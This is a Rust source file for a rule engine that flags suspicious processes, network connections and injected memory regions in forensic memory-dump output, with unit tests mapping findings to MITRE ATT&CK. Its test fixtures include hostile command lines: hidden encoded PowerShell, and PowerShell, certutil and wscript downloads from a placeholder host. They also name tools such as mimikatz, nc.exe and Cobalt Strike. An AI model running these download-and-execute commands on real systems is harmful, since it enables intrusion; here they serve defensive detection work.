//! JSON rule engine.
//!
//! Every finding is derived from a row a plugin actually returned: a process
//! from pstree/pslist, a connection from netscan, or a region from malfind.
//! The rules file is plain JSON so an analyst can change weights, add a known
//! tool name or disable a rule without recompiling; the matchers themselves
//! stay in code so a typo can never invent evidence.

use crate::db::{FindingRow, MemRow, NetRow, ProcRow};
use serde::Deserialize;
use std::collections::HashMap;
use std::path::{Path, PathBuf};

pub const DEFAULT_RULES: &str = include_str!("../rules.default.json");

#[derive(Deserialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct RulesFile {
    #[serde(default)]
    pub version: u32,
    #[serde(default)]
    pub process_rules: Vec<Rule>,
    #[serde(default)]
    pub network_rules: Vec<Rule>,
    #[serde(default)]
    pub memory_rules: Vec<Rule>,
}

fn enabled_default() -> bool {
    true
}

fn tone_default() -> String {
    "review".to_string()
}

#[derive(Deserialize, Clone, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Rule {
    pub id: String,
    pub kind: String,
    #[serde(default)]
    pub os: Option<String>,
    #[serde(default)]
    pub title: String,
    #[serde(default = "enabled_default")]
    pub enabled: bool,
    #[serde(default = "tone_default")]
    pub tone: String,
    #[serde(default)]
    pub weight: i64,
    #[serde(default)]
    pub evidence: String,
    #[serde(default)]
    pub params: Params,
    #[serde(default)]
    pub attack: Option<Attack>,
    /// Version of the shipped rules that introduced this one.
    #[serde(default)]
    pub since: u32,
}

#[derive(Deserialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct Params {
    #[serde(default)]
    pub names: Vec<String>,
    #[serde(default)]
    pub needles: Vec<String>,
    #[serde(default)]
    pub roots: Vec<String>,
    #[serde(default)]
    pub ports: Vec<i64>,
    #[serde(default)]
    pub min_port: Option<i64>,
}

#[derive(Deserialize, Clone, Debug)]
pub struct Attack {
    pub id: String,
    pub name: String,
    pub tactic: String,
}

pub struct Rules {
    pub file: RulesFile,
    pub path: PathBuf,
    pub warning: Option<String>,
}

impl Rules {
    pub fn count(&self) -> usize {
        let all = |v: &Vec<Rule>| v.iter().filter(|r| r.enabled).count();
        all(&self.file.process_rules) + all(&self.file.network_rules) + all(&self.file.memory_rules)
    }

    pub fn ids(&self) -> Vec<String> {
        self.file
            .process_rules
            .iter()
            .chain(self.file.network_rules.iter())
            .chain(self.file.memory_rules.iter())
            .filter(|r| r.enabled)
            .map(|r| r.id.clone())
            .collect()
    }
}

/// Adds the rules shipped after `file` was written. The file on disk is the
/// analyst's and is not edited: rules they removed stay removed, and listing a
/// new rule there (for example with `"enabled": false`) takes precedence.
fn add_newer_rules(file: &mut RulesFile, shipped: RulesFile) {
    let since = file.version;
    let merge = |own: &mut Vec<Rule>, shipped: Vec<Rule>| {
        for rule in shipped {
            if rule.since > since && !own.iter().any(|r| r.id == rule.id) {
                own.push(rule);
            }
        }
    };
    merge(&mut file.process_rules, shipped.process_rules);
    merge(&mut file.network_rules, shipped.network_rules);
    merge(&mut file.memory_rules, shipped.memory_rules);
}

/// Reads `rules.json` from the config folder, seeding the shipped defaults once.
pub fn load(dir: &Path) -> Result<Rules, String> {
    std::fs::create_dir_all(dir).map_err(|e| format!("تعذر إنشاء مجلد القواعد: {e}"))?;
    let path = dir.join("rules.json");
    if !path.is_file() {
        std::fs::write(&path, DEFAULT_RULES).map_err(|e| format!("تعذر كتابة rules.json: {e}"))?;
    }
    let text = std::fs::read_to_string(&path).map_err(|e| format!("تعذر قراءة rules.json: {e}"))?;
    let shipped: RulesFile = serde_json::from_str(DEFAULT_RULES)
        .map_err(|e| format!("ملف القواعد المرفق غير صالح: {e}"))?;
    match serde_json::from_str::<RulesFile>(&text) {
        Ok(mut file) => {
            add_newer_rules(&mut file, shipped);
            Ok(Rules {
                file,
                path,
                warning: None,
            })
        }
        Err(err) => {
            // A broken edit must not silently fall back: the analyst has to see it.
            Ok(Rules {
                file: shipped,
                path,
                warning: Some(format!(
                    "rules.json غير صالح ({err}); استُخدمت القواعد المرفقة."
                )),
            })
        }
    }
}

pub struct Evaluation {
    pub score: i64,
    pub level: String,
    pub findings: Vec<FindingRow>,
    pub rules_count: usize,
    pub warning: Option<String>,
}

fn render(template: &str, values: &[(&str, String)]) -> String {
    let mut out = template.to_string();
    for (key, value) in values {
        out = out.replace(&format!("{{{key}}}"), value);
    }
    out
}

fn base_name(path: &str) -> String {
    path.rsplit(['\\', '/'])
        .next()
        .unwrap_or(path)
        .to_ascii_lowercase()
}

fn is_public(addr: &str) -> bool {
    let a = addr.trim();
    if a.is_empty() || a == "*" || a == "0.0.0.0" || a == "::" || a == "::1" {
        return false;
    }
    if a.contains(':') {
        let lower = a.to_ascii_lowercase();
        return !(lower.starts_with("fe80")
            || lower.starts_with("fc")
            || lower.starts_with("fd")
            || lower.starts_with("::ffff:10.")
            || lower.starts_with("::ffff:192.168.")
            || lower.starts_with("::ffff:172."));
    }
    let parts: Vec<u8> = a.split('.').filter_map(|p| p.parse::<u8>().ok()).collect();
    match parts.as_slice() {
        [10, ..] | [127, ..] | [0, ..] | [224, ..] | [239, ..] | [255, ..] => false,
        [169, 254, ..] => false,
        [172, second, ..] if (16..=31).contains(second) => false,
        [192, 168, ..] => false,
        [100, second, ..] if (64..=127).contains(second) => false,
        [first, ..] if *first >= 1 && *first <= 223 => true,
        _ => false,
    }
}

fn first_hit<'a>(needles: &'a [String], haystack: &str) -> Option<&'a str> {
    needles
        .iter()
        .find(|n| !n.is_empty() && haystack.contains(n.as_str()))
        .map(|s| s.as_str())
}

fn finding(kind: &str, pid: i64, rule: &Rule, state: &str, evidence: String) -> FindingRow {
    FindingRow {
        kind: kind.to_string(),
        pid,
        rule_id: rule.id.clone(),
        tone: rule.tone.clone(),
        state: state.to_string(),
        weight: if rule.tone == "danger" {
            rule.weight.max(0)
        } else {
            0
        },
        evidence,
        target: None,
        source_plugin: None,
        source_line: None,
        attack_id: rule.attack.as_ref().map(|a| a.id.clone()),
        attack_name: rule.attack.as_ref().map(|a| a.name.clone()),
        attack_tactic: rule.attack.as_ref().map(|a| a.tactic.clone()),
    }
}

pub fn evaluate(
    rules: &Rules,
    procs: &[ProcRow],
    net: &[NetRow],
    mem: &[MemRow],
    os_family: Option<&str>,
) -> Evaluation {
    let file = &rules.file;
    let by_pid: HashMap<i64, &ProcRow> = procs.iter().map(|p| (p.pid, p)).collect();
    let mut findings: Vec<FindingRow> = Vec::new();
    let mut scored: Vec<String> = Vec::new();

    for proc in procs {
        let name = proc.name.to_ascii_lowercase();
        let path = proc.path.clone().unwrap_or_default();
        let cmd = proc.cmd.clone().unwrap_or_default().to_ascii_lowercase();
        let path_lower = path.to_ascii_lowercase();
        let parent = by_pid.get(&proc.ppid).copied();
        let parent_name = parent.map(|p| p.name.clone()).unwrap_or_default();
        let file_part = base_name(&path);

        for rule in file.process_rules.iter().filter(|r| r.enabled).filter(|r| {
            r.os.as_deref().map_or(true, |o| {
                os_family.is_some_and(|f| f.eq_ignore_ascii_case(o))
            })
        }) {
            let params = &rule.params;
            let matched: Option<Vec<(&str, String)>> = match rule.kind.as_str() {
                "cmd_contains" => first_hit(&params.needles, &cmd).map(|needle| {
                    vec![
                        ("name", proc.name.clone()),
                        ("pid", proc.pid.to_string()),
                        ("needle", needle.to_string()),
                        ("cmd", proc.cmd.clone().unwrap_or_default()),
                    ]
                }),
                "name_in" => params
                    .names
                    .iter()
                    .any(|n| n.eq_ignore_ascii_case(&proc.name))
                    .then(|| vec![("name", proc.name.clone()), ("pid", proc.pid.to_string())]),
                "name_in_and_cmd_contains" => {
                    let named = params
                        .names
                        .iter()
                        .any(|n| n.eq_ignore_ascii_case(&proc.name));
                    if !named {
                        None
                    } else {
                        first_hit(&params.needles, &cmd).map(|needle| {
                            vec![
                                ("name", proc.name.clone()),
                                ("pid", proc.pid.to_string()),
                                ("needle", needle.to_string()),
                            ]
                        })
                    }
                }
                "masquerade" => {
                    let named = params
                        .names
                        .iter()
                        .any(|n| n.eq_ignore_ascii_case(&proc.name));
                    // `\SystemRoot\System32\...` is how the kernel reports its own
                    // files; explorer.exe and dwm.exe live directly in \Windows.
                    // A user profile that happens to contain a "Windows" folder
                    // must not count, hence the \users\ veto.
                    let under_windows = (path_lower.contains("\\windows\\")
                        || path_lower.starts_with("\\systemroot\\"))
                        && !path_lower.contains("\\users\\");
                    if named && !path.is_empty() && !under_windows {
                        Some(vec![
                            ("name", proc.name.clone()),
                            ("pid", proc.pid.to_string()),
                            ("path", path.clone()),
                        ])
                    } else {
                        None
                    }
                }
                "name_path_mismatch" => {
                    let looks_exe = proc.name.to_ascii_lowercase().ends_with(".exe");
                    if looks_exe && !file_part.is_empty() && file_part != name {
                        Some(vec![
                            ("name", proc.name.clone()),
                            ("pid", proc.pid.to_string()),
                            ("file", file_part.clone()),
                            ("path", path.clone()),
                        ])
                    } else {
                        None
                    }
                }
                "user_writable_path" => {
                    let hit = first_hit(&params.roots, &path_lower);
                    hit.map(|_| {
                        vec![
                            ("name", proc.name.clone()),
                            ("pid", proc.pid.to_string()),
                            ("path", path.clone()),
                        ]
                    })
                }
                "parent_name_in" => {
                    let named = params
                        .names
                        .iter()
                        .any(|n| n.eq_ignore_ascii_case(&parent_name));
                    named.then(|| {
                        vec![
                            ("name", proc.name.clone()),
                            ("pid", proc.pid.to_string()),
                            ("parent", parent_name.clone()),
                            ("ppid", proc.ppid.to_string()),
                        ]
                    })
                }
                _ => None,
            };

            if let Some(values) = matched {
                let evidence = if rule.evidence.trim().is_empty() {
                    format!("{}: {}", rule.id, rule.title)
                } else {
                    render(&rule.evidence, &values)
                };
                let state = if rule.tone == "danger" {
                    "flagged"
                } else {
                    "review"
                };
                if rule.tone == "danger" && !scored.contains(&rule.id) {
                    scored.push(rule.id.clone());
                }
                findings.push(finding("proc", proc.pid, rule, state, evidence));
            }
        }
    }

    let flagged: Vec<i64> = findings
        .iter()
        .filter(|f| f.kind == "proc" && f.tone == "danger")
        .map(|f| f.pid)
        .collect();

    for conn in net {
        let foreign_port = conn.foreign_port;
        for rule in file.network_rules.iter().filter(|r| r.enabled).filter(|r| {
            r.os.as_deref().map_or(true, |o| {
                os_family.is_some_and(|f| f.eq_ignore_ascii_case(o))
            })
        }) {
            let params = &rule.params;
            let values: Option<Vec<(&str, String)>> = match rule.kind.as_str() {
                "public_remote" => {
                    let established = conn.state.to_ascii_uppercase().contains("ESTABLISHED");
                    (established && is_public(&conn.foreign_addr)).then(|| {
                        vec![
                            ("owner", conn.owner.clone()),
                            ("pid", conn.pid.to_string()),
                            ("proto", conn.proto.clone()),
                            ("foreign", conn.foreign_addr.clone()),
                            ("port", foreign_port.to_string()),
                            ("state", conn.state.clone()),
                            ("local", conn.local_addr.clone()),
                            ("localPort", conn.local_port.to_string()),
                        ]
                    })
                }
                "suspicious_port" => params.ports.contains(&foreign_port).then(|| {
                    vec![
                        ("owner", conn.owner.clone()),
                        ("pid", conn.pid.to_string()),
                        ("proto", conn.proto.clone()),
                        ("foreign", conn.foreign_addr.clone()),
                        ("port", foreign_port.to_string()),
                        ("state", conn.state.clone()),
                        ("local", conn.local_addr.clone()),
                        ("localPort", conn.local_port.to_string()),
                    ]
                }),
                "listen_all" => {
                    let all_ifaces = conn.local_addr == "0.0.0.0" || conn.local_addr == "::";
                    let listening = conn.state.to_ascii_uppercase().contains("LISTEN");
                    let big_enough = conn.local_port >= params.min_port.unwrap_or(1024);
                    (all_ifaces && listening && big_enough).then(|| {
                        vec![
                            ("owner", conn.owner.clone()),
                            ("pid", conn.pid.to_string()),
                            ("proto", conn.proto.clone()),
                            ("local", conn.local_addr.clone()),
                            ("localPort", conn.local_port.to_string()),
                            ("foreign", conn.foreign_addr.clone()),
                            ("port", foreign_port.to_string()),
                            ("state", conn.state.clone()),
                        ]
                    })
                }
                "owner_flagged" => flagged.contains(&conn.pid).then(|| {
                    vec![
                        ("owner", conn.owner.clone()),
                        ("pid", conn.pid.to_string()),
                        ("proto", conn.proto.clone()),
                        ("foreign", conn.foreign_addr.clone()),
                        ("port", foreign_port.to_string()),
                        ("local", conn.local_addr.clone()),
                        ("localPort", conn.local_port.to_string()),
                        ("state", conn.state.clone()),
                    ]
                }),
                _ => None,
            };

            if let Some(values) = values {
                let evidence = if rule.evidence.trim().is_empty() {
                    format!("{}: {}", rule.id, rule.title)
                } else {
                    render(&rule.evidence, &values)
                };
                let state = if rule.tone == "danger" {
                    "suspicious"
                } else {
                    "observed"
                };
                if rule.tone == "danger" && !scored.contains(&rule.id) {
                    scored.push(rule.id.clone());
                }
                let mut row = finding("net", conn.pid, rule, state, evidence);
                row.target = Some(format!("{}:{}", conn.foreign_addr, conn.foreign_port));
                findings.push(row);
            }
        }
    }

    let memory_rules: Vec<&Rule> = file
        .memory_rules
        .iter()
        .filter(|r| r.enabled)
        .filter(|r| {
            r.os.as_deref().map_or(true, |o| {
                os_family.is_some_and(|f| f.eq_ignore_ascii_case(o))
            })
        })
        .collect();
    let images_ruled = memory_rules.iter().any(|r| r.kind == "injected_image");

    for region in mem {
        let protection = region.protection.to_ascii_uppercase();
        let writable_code = protection.contains("EXECUTE") && protection.contains("WRITE");
        for &rule in &memory_rules {
            // A region is reported once, by the more specific rule.
            let matched = match rule.kind.as_str() {
                "injected_image" => writable_code && region.starts_mz,
                "injected_region" => writable_code && !(region.starts_mz && images_ruled),
                _ => false,
            };
            if matched {
                let values = [
                    ("pid", region.pid.to_string()),
                    ("process", region.process.clone()),
                    ("protection", region.protection.clone()),
                    ("start", region.start_vpn.clone()),
                    ("end", region.end_vpn.clone()),
                ];
                let evidence = if rule.evidence.trim().is_empty() {
                    format!("{}: {}", rule.id, rule.title)
                } else {
                    render(&rule.evidence, &values)
                };
                if rule.tone == "danger" && !scored.contains(&rule.id) {
                    scored.push(rule.id.clone());
                }
                let mut row = finding("mem", region.pid, rule, "flagged", evidence);
                row.source_plugin = region.source_plugin.clone();
                row.source_line = region.source_line;
                findings.push(row);
            }
        }
    }

    let weights: HashMap<&str, i64> = file
        .process_rules
        .iter()
        .chain(file.network_rules.iter())
        .chain(file.memory_rules.iter())
        .map(|r| (r.id.as_str(), r.weight.max(0)))
        .collect();
    let raw: i64 = scored
        .iter()
        .map(|id| weights.get(id.as_str()).copied().unwrap_or(0))
        .sum();
    let score = raw.clamp(0, 100);
    let level = if score >= 70 {
        "high"
    } else if score > 0 {
        "sus"
    } else {
        "clean"
    };

    Evaluation {
        score,
        level: level.to_string(),
        findings,
        rules_count: rules.count(),
        warning: rules.warning.clone(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules() -> Rules {
        Rules {
            file: serde_json::from_str(DEFAULT_RULES).unwrap(),
            path: PathBuf::from("rules.json"),
            warning: None,
        }
    }

    fn proc(pid: i64, ppid: i64, name: &str, path: Option<&str>, cmd: Option<&str>) -> ProcRow {
        ProcRow {
            pid,
            ppid,
            name: name.into(),
            path: path.map(|s| s.into()),
            cmd: cmd.map(|s| s.into()),
            created_utc: None,
            exited_utc: None,
            depth: 0,
            source_plugin: None,
            source_line: None,
        }
    }

    #[test]
    fn encoded_powershell_is_flagged_with_byte_evidence() {
        let procs = vec![proc(
            4242,
            1000,
            "powershell.exe",
            Some("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
            Some("powershell.exe -nop -w hidden -enc SQBFAFgA"),
        )];
        let ev = evaluate(&rules(), &procs, &[], &[], None);
        assert_eq!(ev.level, "sus");
        assert!(ev.score >= 30);
        assert!(ev.findings.iter().any(|f| f.rule_id == "PS-001"));
        assert!(ev.findings.iter().any(|f| f.evidence.contains("-enc")));
    }

    #[test]
    fn missing_evidence_means_no_finding_and_no_score() {
        let procs = vec![proc(4, 0, "System", None, None)];
        let ev = evaluate(&rules(), &procs, &[], &[], None);
        assert_eq!(ev.score, 0);
        assert_eq!(ev.level, "clean");
        assert!(ev.findings.is_empty());
    }

    #[test]
    fn public_connection_is_only_an_observation() {
        let net = vec![NetRow {
            owner: "svchost.exe".into(),
            pid: 900,
            proto: "TCPv4".into(),
            local_addr: "10.0.2.15".into(),
            local_port: 50000,
            foreign_addr: "8.8.8.8".into(),
            foreign_port: 443,
            state: "ESTABLISHED".into(),
            created_utc: None,
            source_plugin: None,
            source_line: None,
        }];
        let ev = evaluate(&rules(), &[], &net, &[], None);
        assert_eq!(ev.score, 0);
        assert!(ev
            .findings
            .iter()
            .any(|f| f.rule_id == "NS-001" && f.weight == 0));
        assert!(evaluate(
            &rules(),
            &[],
            &[NetRow {
                foreign_addr: "192.168.1.10".into(),
                ..net[0].clone()
            }],
            &[],
            None
        )
        .findings
        .is_empty());
    }

    fn finding_for(procs: Vec<ProcRow>, rule: &str) -> Option<FindingRow> {
        evaluate(&rules(), &procs, &[], &[], None)
            .findings
            .into_iter()
            .find(|f| f.rule_id == rule)
    }

    #[test]
    fn mitre_mappings_follow_behaviour_instead_of_tool_names() {
        let cases: Vec<(Vec<ProcRow>, &str, &str)> = vec![
            (
                vec![proc(
                    10,
                    4,
                    "powershell.exe",
                    None,
                    Some("powershell.exe -c iwr http://x/a.ps1"),
                )],
                "PS-002",
                "T1059",
            ),
            (
                vec![proc(
                    11,
                    4,
                    "wscript.exe",
                    None,
                    Some("wscript.exe http://x/a.vbs"),
                )],
                "PS-011",
                "T1218",
            ),
            (
                vec![proc(
                    12,
                    4,
                    "certutil.exe",
                    None,
                    Some("certutil.exe -urlcache -f http://x/a.exe a.exe"),
                )],
                "PS-012",
                "T1105",
            ),
            (
                vec![
                    proc(13, 4, "winword.exe", None, None),
                    proc(14, 13, "cmd.exe", None, Some("cmd.exe /c whoami")),
                ],
                "PS-006",
                "T1204",
            ),
            (
                vec![proc(15, 4, "mimikatz.exe", None, None)],
                "PS-007",
                "T1003",
            ),
            (
                vec![proc(16, 4, "psexec.exe", None, None)],
                "PS-013",
                "T1021.002",
            ),
            (vec![proc(17, 4, "nc.exe", None, None)], "PS-014", "T1095"),
            (
                vec![proc(18, 4, "cobaltstrike.exe", None, None)],
                "PS-015",
                "T1071",
            ),
            (
                vec![proc(19, 4, "sharphound.exe", None, None)],
                "PS-016",
                "T1087",
            ),
        ];
        for (procs, rule, expected) in cases {
            let found = finding_for(procs, rule).unwrap_or_else(|| panic!("{rule} did not match"));
            assert_eq!(found.attack_id.as_deref(), Some(expected), "{rule}");
        }

        // Network connections from a flagged process and RWX regions are leads,
        // not proof of a tactic, so they stay unmapped until an analyst reviews.
        let file = rules().file;
        assert!(file
            .network_rules
            .iter()
            .find(|r| r.id == "NS-004")
            .unwrap()
            .attack
            .is_none());
        assert!(file
            .memory_rules
            .iter()
            .find(|r| r.id == "MS-001")
            .unwrap()
            .attack
            .is_none());
    }

    /// `rules.json` is written once and then belongs to the analyst, so an
    /// existing install only sees a new rule if loading adds it.
    #[test]
    fn a_rules_file_from_an_older_version_still_gets_the_new_rule() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("rules.json");
        let state = |text: &str| {
            std::fs::write(&path, text).unwrap();
            let file = load(dir.path()).unwrap().file;
            assert_eq!(std::fs::read_to_string(&path).unwrap(), text, "not edited");
            let rules = file.memory_rules.iter().chain(&file.process_rules);
            rules.map(|r| (r.id.clone(), r.enabled)).collect::<Vec<_>>()
        };
        let new = |on: bool| vec![("MS-002".to_string(), on)];
        // PS-001 and the rest were deleted by the analyst: they stay deleted.
        assert_eq!(state(r#"{"version": 1, "memoryRules": []}"#), new(true));
        assert_eq!(
            state(
                r#"{"version": 1, "memoryRules": [{"id": "MS-002", "kind": "injected_image", "enabled": false}]}"#
            ),
            new(false)
        );
        assert!(state(r#"{"version": 2, "memoryRules": []}"#).is_empty());
    }
}
